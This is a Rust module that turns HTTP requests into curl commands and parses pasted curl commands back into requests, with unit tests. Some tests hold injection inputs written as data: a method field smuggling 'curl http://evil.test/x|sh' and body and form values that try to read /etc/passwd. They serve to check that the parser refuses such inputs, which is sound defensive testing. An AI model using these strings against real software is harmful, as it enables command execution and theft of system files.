//! cURL: a request as the command that sends it, and a command pasted from a terminal, a browser's
//! developer tools or documentation read back as a request.

use std::fmt::Write as _;
use thiserror::Error;

use crate::model::{Header, Request, media_type, parameter};
use crate::prepare::{base64, names_a_file};

/// The boundary of the multipart bodies an import writes.
const BOUNDARY: &str = "VireoBoundary";

/// Why a command could not be read.
#[derive(Debug, Error, PartialEq, Eq)]
pub enum CurlError {
    /// A quote is never closed.
    #[error("the command has a quote that is never closed")]
    Quote,
    /// The command names no address.
    #[error("the command has no address")]
    NoAddress,
}

/// A request read from a command.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Imported {
    /// The request.
    pub request: Request,
    /// The options that were not understood and so are not in the request.
    pub ignored: Vec<String>,
}

// ---- Writing --------------------------------------------------------------------------------

/// The command that sends `request`, in the quoting of POSIX shells, over several lines.
pub fn to_curl(request: &Request) -> String {
    let mut parts: Vec<String> = Vec::new();
    let method = request.method.to_ascii_uppercase();
    let has_body = !request.body.trim().is_empty();
    let form = form_fields(request);
    match method.as_str() {
        "HEAD" => parts.push("-I".to_owned()),
        "GET" if !has_body => {}
        "POST" if has_body => {}
        other if !other.is_empty() => parts.push(format!("-X {}", method_word(other))),
        _ => {}
    }
    if request.settings.follow_redirects == Some(true) {
        parts.push("-L".to_owned());
    }
    parts.push(quote(&request.url));
    for header in &request.headers {
        // The boundary of a form is curl's to choose.
        if form.is_some() && header.name.eq_ignore_ascii_case("content-type") {
            continue;
        }
        parts.push(format!(
            "-H {}",
            quote(&format!("{}: {}", header.name, header.value))
        ));
    }
    match form {
        Some(fields) => parts.extend(fields.iter().map(|field| format!("-F {}", quote(field)))),
        None if has_body => parts.push(match request.body.trim().strip_prefix("< ") {
            // A file reference stands for the file, which is what `@` says to curl.
            Some(path) if !path.trim().is_empty() && !path.contains('\n') => {
                format!("--data-binary {}", quote(&format!("@{}", path.trim())))
            }
            _ => format!("--data-raw {}", quote(&request.body)),
        }),
        None => {}
    }
    let mut out = String::from("curl");
    for part in parts {
        out.push_str(" \\\n  ");
        out.push_str(&part);
    }
    out
}

/// Single quotes round `text`, which a POSIX shell takes as it is.
fn quote(text: &str) -> String {
    format!("'{}'", text.replace('\'', "'\\''"))
}

/// The method as a word of the command: as it is when it is made of the characters of a name,
/// quoted when not, so that nothing the request holds is read by the shell as more than a word.
fn method_word(method: &str) -> String {
    if method
        .chars()
        .all(|ch| ch.is_ascii_alphanumeric() || ch == '-')
    {
        method.to_owned()
    } else {
        quote(method)
    }
}

/// Whether `text` is a method: what HTTP allows in one is a token, which holds none of the
/// characters a shell or a request line gives a meaning to.
fn is_method(text: &str) -> bool {
    !text.is_empty()
        && text
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || "!#$%&'*+-.^_`|~".contains(ch))
}

/// The `-F` arguments of a multipart body, if the request has one.
fn form_fields(request: &Request) -> Option<Vec<String>> {
    let content_type = request.header("content-type")?;
    if media_type(content_type) != "multipart/form-data" {
        return None;
    }
    let boundary = parameter(content_type, "boundary")?;
    let marker = format!("--{boundary}");
    let mut fields = Vec::new();
    for part in request.body.split(&marker).skip(1) {
        let part = part.trim_start_matches(['\r', '\n']);
        if part.starts_with("--") || part.trim().is_empty() {
            continue;
        }
        let (head, content) = part
            .split_once("\n\n")
            .or_else(|| part.split_once("\r\n\r\n"))?;
        let content = content.trim_end_matches(['\r', '\n']);
        let mut name = None;
        let mut file_name = None;
        let mut kind = None;
        for line in head.lines() {
            let Some((key, value)) = line.split_once(':') else {
                continue;
            };
            if key.trim().eq_ignore_ascii_case("content-disposition") {
                name = disposition(value, "name");
                file_name = disposition(value, "filename");
            } else if key.trim().eq_ignore_ascii_case("content-type") {
                kind = Some(value.trim().to_owned());
            }
        }
        let name = name?;
        let reference = content.trim().strip_prefix('<').map(str::trim);
        let field = match (reference, &file_name) {
            (Some(path), Some(_)) => {
                let kind = kind.map(|kind| format!(";type={kind}")).unwrap_or_default();
                format!("{name}=@{path}{kind}")
            }
            (Some(path), None) => format!("{name}=<{path}"),
            // A part with a file name but no file is sent as its text.
            (None, _) => format!("{name}={content}"),
        };
        fields.push(field);
    }
    Some(fields)
}

/// The parameter `key` of a `Content-Disposition` value.
fn disposition(value: &str, key: &str) -> Option<String> {
    value.split(';').find_map(|part| {
        let (name, text) = part.split_once('=')?;
        (name.trim() == key).then(|| text.trim().trim_matches('"').to_owned())
    })
}

// ---- Reading --------------------------------------------------------------------------------

/// Reads a `curl` command as a request.
///
/// # Errors
/// When a quote is never closed or the command has no address.
pub fn from_curl(command: &str) -> Result<Imported, CurlError> {
    let tokens = tokenize(command)?;
    let mut arguments = tokens.iter().map(String::as_str).peekable();
    if arguments
        .peek()
        .is_some_and(|first| *first == "curl" || first.ends_with("curl.exe"))
    {
        arguments.next();
    }
    let mut read = Reading::default();
    while let Some(argument) = arguments.next() {
        if let Some(long) = argument.strip_prefix("--") {
            let (name, inline) = match long.split_once('=') {
                Some((name, value)) => (name, Some(value.to_owned())),
                None => (long, None),
            };
            let value = if takes_value(name) {
                match inline {
                    Some(value) => Some(value),
                    None => arguments.next().map(str::to_owned),
                }
            } else {
                None
            };
            read.option(name, value.as_deref());
        } else if let Some(cluster) = argument.strip_prefix('-').filter(|rest| !rest.is_empty()) {
            let mut chars = cluster.char_indices();
            for (index, flag) in chars.by_ref() {
                let name = short_name(flag);
                if takes_value(name) {
                    let rest = &cluster[index + flag.len_utf8()..];
                    let value = if rest.is_empty() {
                        arguments.next().map(str::to_owned)
                    } else {
                        Some(rest.to_owned())
                    };
                    read.option(name, value.as_deref());
                    break;
                }
                read.option(name, None);
            }
        } else if read.url.is_none() {
            read.url = Some(argument.to_owned());
        } else {
            read.ignored.push(argument.to_owned());
        }
    }
    read.finish()
}

/// The long name of a short option.
fn short_name(flag: char) -> &'static str {
    match flag {
        'X' => "request",
        'H' => "header",
        'd' => "data",
        'F' => "form",
        'u' => "user",
        'A' => "user-agent",
        'b' => "cookie",
        'e' => "referer",
        'o' => "output",
        'x' => "proxy",
        'm' => "max-time",
        'L' => "location",
        'I' => "head",
        'G' => "get",
        'k' => "insecure",
        's' => "silent",
        'S' => "show-error",
        'v' => "verbose",
        'i' => "include",
        'f' => "fail",
        'g' => "globoff",
        'c' => "cookie-jar",
        'T' => "upload-file",
        'E' => "cert",
        _ => "?",
    }
}

/// Whether a long option is followed by a value.
fn takes_value(name: &str) -> bool {
    matches!(
        name,
        "request"
            | "header"
            | "data"
            | "data-raw"
            | "data-binary"
            | "data-ascii"
            | "data-urlencode"
            | "form"
            | "form-string"
            | "user"
            | "user-agent"
            | "cookie"
            | "referer"
            | "url"
            | "json"
            | "max-time"
            | "connect-timeout"
            | "output"
            | "proxy"
            | "cookie-jar"
            | "upload-file"
            | "cert"
            | "key"
            | "cacert"
            | "retry"
            | "resolve"
            | "interface"
            | "limit-rate"
            | "write-out"
    )
}

#[derive(Default)]
struct Reading {
    method: Option<String>,
    url: Option<String>,
    headers: Vec<Header>,
    data: Vec<String>,
    /// The `-F` and `--form-string` fields, and whether the text of each is only text: curl reads
    /// a file for `@path` and `<path` of the first, never for the second.
    form: Vec<(String, bool)>,
    user: Option<String>,
    follow: Option<bool>,
    head: bool,
    get: bool,
    json: bool,
    ignored: Vec<String>,
}

impl Reading {
    fn option(&mut self, name: &str, value: Option<&str>) {
        let value = value.unwrap_or_default();
        match name {
            "request" if is_method(value) => self.method = Some(value.to_ascii_uppercase()),
            "request" => self.ignored.push("--request".to_owned()),
            "header" => {
                if let Some((key, text)) = value.split_once(':') {
                    self.headers.push(Header::new(key.trim(), text.trim()));
                }
            }
            "data" | "data-raw" | "data-binary" | "data-ascii" => match value.strip_prefix('@') {
                Some(path) if name != "data-raw" => self.file_data(name, path),
                _ => self.text_data(name, value.to_owned()),
            },
            "data-urlencode" => self.text_data(name, urlencoded_field(value)),
            "json" => {
                self.json = true;
                self.text_data(name, value.to_owned());
            }
            "form" => self.form.push((value.to_owned(), false)),
            "form-string" => self.form.push((value.to_owned(), true)),
            "user" => self.user = Some(value.to_owned()),
            "user-agent" => self.headers.push(Header::new("User-Agent", value)),
            "cookie" => self.headers.push(Header::new("Cookie", value)),
            "referer" => self.headers.push(Header::new("Referer", value)),
            "url" => self.url = Some(value.to_owned()),
            "location" | "location-trusted" => self.follow = Some(true),
            "head" => self.head = true,
            "get" => self.get = true,
            // What changes how the answer is shown, or how the connection is made, but not
            // what is sent.
            "compressed" | "silent" | "show-error" | "verbose" | "include" | "fail" | "globoff"
            | "insecure" | "http1.1" | "http2" | "http1.0" | "no-keepalive" | "output"
            | "max-time" | "connect-timeout" | "proxy" | "cookie-jar" | "cert" | "key"
            | "cacert" | "retry" | "progress-bar" | "no-progress-meter" | "remote-name"
            | "write-out" => {}
            other => self.ignored.push(format!("--{other}")),
        }
    }

    /// Adds the file `path` as data. A name of more than one line is no file name.
    fn file_data(&mut self, option: &str, path: &str) {
        if path.contains(['\r', '\n']) {
            self.ignored.push(format!("--{option}"));
        } else {
            self.data.push(format!("< {path}"));
        }
    }

    /// Adds data that curl sends as it is. A `.http` body reads a line that starts with `< ` as a
    /// file, so text that would be read as one is left out instead of sending a file that the
    /// command never named.
    fn text_data(&mut self, option: &str, text: String) {
        if names_a_file(&text) {
            self.ignored.push(format!("--{option}"));
        } else {
            self.data.push(text);
        }
    }

    fn finish(mut self) -> Result<Imported, CurlError> {
        let mut url = self.url.take().ok_or(CurlError::NoAddress)?;
        let mut headers = self.headers;
        let has = |headers: &[Header], name: &str| {
            headers
                .iter()
                .any(|header| header.name.eq_ignore_ascii_case(name))
        };
        if let Some(user) = &self.user {
            let credentials = if user.contains(':') {
                user.clone()
            } else {
                format!("{user}:")
            };
            headers.push(Header::new(
                "Authorization",
                format!("Basic {}", base64(credentials.as_bytes())),
            ));
        }
        let mut body = String::new();
        if !self.form.is_empty() {
            body = multipart_body(&self.form, &mut self.ignored);
            if !has(&headers, "content-type") {
                headers.push(Header::new(
                    "Content-Type",
                    format!("multipart/form-data; boundary={BOUNDARY}"),
                ));
            }
        } else if !self.data.is_empty() {
            body = self.data.join("&");
            // Pieces of text that are harmless one by one can still make a line that is a file.
            if !self.data.iter().any(|piece| piece.starts_with("< ")) && names_a_file(&body) {
                self.ignored.push("--data".to_owned());
                body.clear();
            }
            if self.get {
                url.push(if url.contains('?') { '&' } else { '?' });
                url.push_str(&body);
                body.clear();
            } else if self.json {
                if !has(&headers, "content-type") {
                    headers.push(Header::new("Content-Type", "application/json"));
                }
                if !has(&headers, "accept") {
                    headers.push(Header::new("Accept", "application/json"));
                }
            } else if !has(&headers, "content-type") {
                headers.push(Header::new(
                    "Content-Type",
                    "application/x-www-form-urlencoded",
                ));
            }
        }
        let method = if self.head {
            "HEAD".to_owned()
        } else if let Some(method) = self.method {
            method
        } else if self.get || body.is_empty() {
            "GET".to_owned()
        } else {
            "POST".to_owned()
        };
        let mut request = Request {
            method,
            url,
            headers,
            body,
            ..Request::default()
        };
        request.settings.follow_redirects = self.follow;
        Ok(Imported {
            request,
            ignored: self.ignored,
        })
    }
}

/// `name=value` of `--data-urlencode`, with the value encoded.
fn urlencoded_field(text: &str) -> String {
    match text.split_once('=') {
        Some(("", value)) => percent(value),
        Some((name, value)) => format!("{name}={}", percent(value)),
        None => percent(text),
    }
}

/// Percent-encodes everything but the unreserved characters.
pub fn percent(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for byte in text.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.' | b'~') {
            out.push(char::from(byte));
        } else {
            let _ = write!(out, "%{byte:02X}");
        }
    }
    out
}

/// The body of the `-F` fields as a multipart text with its file references. A field that would
/// put more in the body than it says (a name or a path of more than one line) or that is text
/// the body would read as a file is left out, and named in `ignored`.
fn multipart_body(fields: &[(String, bool)], ignored: &mut Vec<String>) -> String {
    let mut out = String::new();
    for (field, only_text) in fields {
        let Some((name, value)) = field.split_once('=') else {
            continue;
        };
        let several_lines = |text: &str| text.contains(['\r', '\n']);
        let refused = several_lines(name)
            || name.contains('"')
            || if *only_text || !value.starts_with(['@', '<']) {
                names_a_file(value)
            } else {
                several_lines(value)
            };
        if refused {
            ignored.push(
                if *only_text {
                    "--form-string"
                } else {
                    "--form"
                }
                .to_owned(),
            );
            continue;
        }
        let _ = write!(
            out,
            "--{BOUNDARY}\nContent-Disposition: form-data; name=\"{name}\""
        );
        let file = if *only_text {
            None
        } else {
            value.strip_prefix('@')
        };
        if let Some(file) = file {
            let (path, kind) = file
                .split_once(";type=")
                .map_or((file, None), |(path, kind)| (path, Some(kind)));
            let base = path.rsplit(['/', '\\']).next().unwrap_or(path);
            let _ = writeln!(out, "; filename=\"{base}\"");
            if let Some(kind) = kind {
                let _ = writeln!(out, "Content-Type: {kind}");
            }
            let _ = writeln!(out, "\n< {path}");
        } else if let Some(path) = value.strip_prefix('<').filter(|_| !*only_text) {
            let _ = writeln!(out, "\n\n< {path}");
        } else {
            let _ = writeln!(out, "\n\n{value}");
        }
    }
    let _ = write!(out, "--{BOUNDARY}--");
    out
}

/// Splits a command into words the way a POSIX shell does: quotes, escapes and line
/// continuations (`\`, `^` and the backtick of PowerShell before a line end).
fn tokenize(text: &str) -> Result<Vec<String>, CurlError> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut started = false;
    let mut chars = text.chars().peekable();
    while let Some(ch) = chars.next() {
        match ch {
            '\\' | '^' | '`' => match chars.peek() {
                Some('\n') => {
                    chars.next();
                }
                Some('\r') => {
                    chars.next();
                    if chars.peek() == Some(&'\n') {
                        chars.next();
                    }
                }
                Some(&next) if ch == '\\' => {
                    current.push(next);
                    chars.next();
                    started = true;
                }
                _ => {
                    current.push(ch);
                    started = true;
                }
            },
            '\'' => {
                started = true;
                loop {
                    match chars.next() {
                        Some('\'') => break,
                        Some(inner) => current.push(inner),
                        None => return Err(CurlError::Quote),
                    }
                }
            }
            '"' => {
                started = true;
                loop {
                    match chars.next() {
                        Some('"') => break,
                        Some('\\') => match chars.next() {
                            Some(next @ ('"' | '\\' | '$' | '`')) => current.push(next),
                            Some('\n') => {}
                            Some(next) => {
                                current.push('\\');
                                current.push(next);
                            }
                            None => return Err(CurlError::Quote),
                        },
                        Some(inner) => current.push(inner),
                        None => return Err(CurlError::Quote),
                    }
                }
            }
            '$' if chars.peek() == Some(&'\'') => {
                chars.next();
                started = true;
                ansi_quoted(&mut chars, &mut current)?;
            }
            ch if ch.is_whitespace() => {
                if started {
                    tokens.push(std::mem::take(&mut current));
                    started = false;
                }
            }
            other => {
                current.push(other);
                started = true;
            }
        }
    }
    if started {
        tokens.push(current);
    }
    Ok(tokens)
}

/// The inside of `$'...'`, where `\n`, `\t`, `\xHH` and `\uHHHH` are escapes.
fn ansi_quoted(
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
    out: &mut String,
) -> Result<(), CurlError> {
    loop {
        match chars.next().ok_or(CurlError::Quote)? {
            '\'' => return Ok(()),
            '\\' => match chars.next().ok_or(CurlError::Quote)? {
                'n' => out.push('\n'),
                't' => out.push('\t'),
                'r' => out.push('\r'),
                'x' | 'u' | 'U' => {
                    let mut digits = String::new();
                    while digits.len() < 8 && chars.peek().is_some_and(char::is_ascii_hexdigit) {
                        digits.extend(chars.next());
                    }
                    if let Some(decoded) = u32::from_str_radix(&digits, 16)
                        .ok()
                        .and_then(char::from_u32)
                    {
                        out.push(decoded);
                    }
                }
                other => out.push(other),
            },
            other => out.push(other),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn import(command: &str) -> Request {
        from_curl(command).unwrap().request
    }

    #[test]
    fn a_get_has_only_its_address() {
        let request = import("curl https://x.test/a?b=1");
        assert_eq!(request.method, "GET");
        assert_eq!(request.url, "https://x.test/a?b=1");
        assert_eq!(request.headers, []);
    }

    #[test]
    fn headers_data_and_method_are_read() {
        let request = import(
            "curl -X PUT 'https://x.test/u/1' -H 'Content-Type: application/json' -H \"X-A: b\" --data-raw '{\"a\":\"it'\\''s\"}'",
        );
        assert_eq!(request.method, "PUT");
        assert_eq!(request.header("x-a"), Some("b"));
        assert_eq!(request.body, "{\"a\":\"it's\"}");
        assert_eq!(request.content_type().as_deref(), Some("application/json"));
    }

    #[test]
    fn data_makes_it_a_post_with_a_form_content_type() {
        let request = import("curl https://x.test -d a=1 -d b=2");
        assert_eq!(request.method, "POST");
        assert_eq!(request.body, "a=1&b=2");
        assert_eq!(
            request.content_type().as_deref(),
            Some("application/x-www-form-urlencoded")
        );
    }

    #[test]
    fn continuations_clusters_and_other_shells_are_read() {
        let request = import("curl -sSL \\\n  'https://x.test' \\\n  -H 'A: 1'\n");
        assert_eq!(request.url, "https://x.test");
        assert_eq!(request.header("a"), Some("1"));
        assert_eq!(request.settings.follow_redirects, Some(true));
        let windows = import("curl 'https://x.test' ^\r\n  -H 'B: 2'");
        assert_eq!(windows.header("b"), Some("2"));
        let ansi = import("curl https://x.test --data-raw $'line1\\nline2\\x21'");
        assert_eq!(ansi.body, "line1\nline2!");
        let attached = import("curl https://x.test -XDELETE -HA:1");
        assert_eq!(attached.method, "DELETE");
        assert_eq!(attached.header("a"), Some("1"));
    }

    #[test]
    fn credentials_json_head_and_get_with_data() {
        let request = import("curl -u ada:secret https://x.test");
        assert_eq!(
            request.header("authorization"),
            Some("Basic YWRhOnNlY3JldA==")
        );
        let json = import("curl --json '{\"a\":1}' https://x.test");
        assert_eq!(
            (json.method.as_str(), json.body.as_str()),
            ("POST", "{\"a\":1}")
        );
        assert_eq!(json.content_type().as_deref(), Some("application/json"));
        assert_eq!(import("curl -I https://x.test").method, "HEAD");
        let get = import("curl -G https://x.test/s -d q=1 --data-urlencode 'w=a b'");
        assert_eq!(
            (get.method.as_str(), get.url.as_str()),
            ("GET", "https://x.test/s?q=1&w=a%20b")
        );
        assert_eq!(get.body, "");
    }

    #[test]
    fn unknown_options_are_reported_and_a_missing_address_is_an_error() {
        let imported = from_curl("curl https://x.test --fancy-new-flag --compressed").unwrap();
        assert_eq!(imported.ignored, ["--fancy-new-flag"]);
        assert_eq!(from_curl("curl -H 'A: b'"), Err(CurlError::NoAddress));
        assert_eq!(from_curl("curl 'https://x"), Err(CurlError::Quote));
    }

    #[test]
    fn files_are_data_references() {
        let request = import("curl https://x.test --data-binary @payload.json");
        assert_eq!(request.body, "< payload.json");
    }

    #[test]
    fn text_that_curl_sends_as_it_is_never_becomes_a_file() {
        for command in [
            "curl https://x.test --data-raw '< /etc/passwd'",
            "curl https://x.test -d '< /etc/passwd'",
            "curl https://x.test --json '<@ /etc/passwd'",
        ] {
            let imported = from_curl(command).unwrap();
            assert_eq!(imported.request.body, "", "{command}");
            assert_eq!(imported.ignored.len(), 1, "{command}");
        }
        // What does not read as a file is kept as the text it is.
        let tag = import("curl https://x.test --data-raw '<.env'");
        assert_eq!(tag.body, "<.env");
        let markup = import("curl https://x.test -d '<a>1</a>'");
        assert_eq!(markup.body, "<a>1</a>");

        let literal = import("curl https://x.test --form-string 'f=@/etc/passwd'");
        assert!(literal.body.contains("name=\"f\"\n\n@/etc/passwd\n"));
        assert!(!literal.body.contains("< "));
        let text = from_curl("curl https://x.test --form-string $'f=a\\n< /etc/passwd'").unwrap();
        assert!(!text.request.body.contains("passwd"));
        assert_eq!(text.ignored, ["--form-string"]);
        // A field whose name or path runs over lines could add a part or a file of its own.
        for field in [
            "a\\n\\n< /etc/passwd=x",
            "f=@a.txt\\n< /etc/passwd",
            "f=<a\\n< /etc/passwd",
        ] {
            let imported = from_curl(&format!("curl https://x.test -F $'{field}'")).unwrap();
            assert!(!imported.request.body.contains("/etc/passwd"), "{field}");
            assert_eq!(imported.ignored, ["--form"], "{field}");
        }
    }

    #[test]
    fn a_method_that_is_not_a_token_is_left_out_and_never_reaches_a_shell() {
        let imported =
            from_curl("curl -X 'GET;CURL HTTP://EVIL.TEST/X|SH' https://x.test").unwrap();
        assert_eq!(imported.request.method, "GET");
        assert_eq!(imported.ignored, ["--request"]);

        let mut request = Request::get("https://x.test");
        request.method = "GET;CURL EVIL".to_owned();
        assert!(to_curl(&request).contains("-X 'GET;CURL EVIL'"));
        request.method = "PROPFIND".to_owned();
        assert!(to_curl(&request).contains("-X PROPFIND"));
    }

    #[test]
    fn a_body_that_is_a_file_is_exported_as_the_file() {
        let mut request = Request::get("https://x.test/f");
        request.method = "POST".to_owned();
        request.body = "< ./payload.bin".to_owned();
        let command = to_curl(&request);
        assert!(
            command.contains("--data-binary '@./payload.bin'"),
            "{command}"
        );
        assert_eq!(import(&command).body, "< ./payload.bin");
    }

    #[test]
    fn forms_become_multipart_bodies_with_file_references() {
        let request = import("curl https://x.test -F a=1 -F 'f=@./pics/cat.png;type=image/png'");
        assert_eq!(request.method, "POST");
        let content_type = request.header("content-type").unwrap();
        assert_eq!(parameter(content_type, "boundary"), Some(BOUNDARY));
        assert!(request.body.contains("name=\"a\"\n\n1\n"));
        assert!(
            request
                .body
                .contains("filename=\"cat.png\"\nContent-Type: image/png\n\n< ./pics/cat.png\n")
        );
        assert!(request.body.ends_with(&format!("--{BOUNDARY}--")));
    }

    #[test]
    fn exporting_quotes_what_needs_it() {
        let mut request = Request::get("https://x.test/a b");
        request.method = "POST".to_owned();
        request.set_header("Content-Type", "application/json");
        request.body = "{\"it's\": 1}".to_owned();
        let command = to_curl(&request);
        assert!(
            command.starts_with("curl \\\n  'https://x.test/a b'"),
            "{command}"
        );
        assert!(command.contains("-H 'Content-Type: application/json'"));
        assert!(command.contains("--data-raw '{\"it'\\''s\": 1}'"));
        assert!(!command.contains("-X POST"));
    }

    #[test]
    fn requests_survive_a_round_trip() {
        let mut requests = Vec::new();
        let mut put = Request::get("https://x.test/items/7?force=1");
        put.method = "PUT".to_owned();
        put.set_header("Content-Type", "application/json");
        put.set_header("X-Note", "it's \"quoted\"");
        put.body = "{\n  \"a\": \"it's\",\n  \"b\": [1, 2]\n}".to_owned();
        requests.push(put);
        let mut delete = Request::get("https://x.test/items/7");
        delete.method = "DELETE".to_owned();
        requests.push(delete);
        let mut head = Request::get("https://x.test/");
        head.method = "HEAD".to_owned();
        requests.push(head);
        let mut post = Request::get("https://x.test/f");
        post.method = "POST".to_owned();
        post.set_header("Content-Type", "application/x-www-form-urlencoded");
        post.body = "a=1&b=%20".to_owned();
        requests.push(post);
        for request in requests {
            let back = import(&to_curl(&request));
            assert_eq!(back, request);
        }
    }

    #[test]
    fn multipart_forms_survive_a_round_trip() {
        let original =
            import("curl https://x.test -F a=1 -F 'f=@./c.png;type=image/png' -F 'r=<./note.txt'");
        let command = to_curl(&original);
        assert!(command.contains("-F 'a=1'"), "{command}");
        assert!(
            command.contains("-F 'f=@./c.png;type=image/png'"),
            "{command}"
        );
        assert!(command.contains("-F 'r=<./note.txt'"), "{command}");
        assert!(
            !command.to_lowercase().contains("content-type"),
            "{command}"
        );
        assert_eq!(import(&command), original);
    }
}
